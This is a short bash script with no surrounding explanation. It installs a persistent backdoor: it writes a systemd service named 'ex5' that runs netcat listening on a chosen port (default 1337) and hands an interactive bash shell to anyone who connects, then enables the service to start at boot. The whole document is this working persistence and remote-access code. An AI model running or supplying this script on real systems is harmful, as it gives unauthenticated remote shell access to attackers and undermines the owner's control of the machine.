#!/bin/bash

PORT=$1
if [ -z "${PORT}" ]; then
    PORT=1337
fi

cat - > /etc/systemd/system/ex5.service << EOF
[Service]
ExecStart=/usr/bin/nc -lvp $PORT -c "/bin/bash -i"
EOF

systemctl daemon-reload
systemctl enable ex5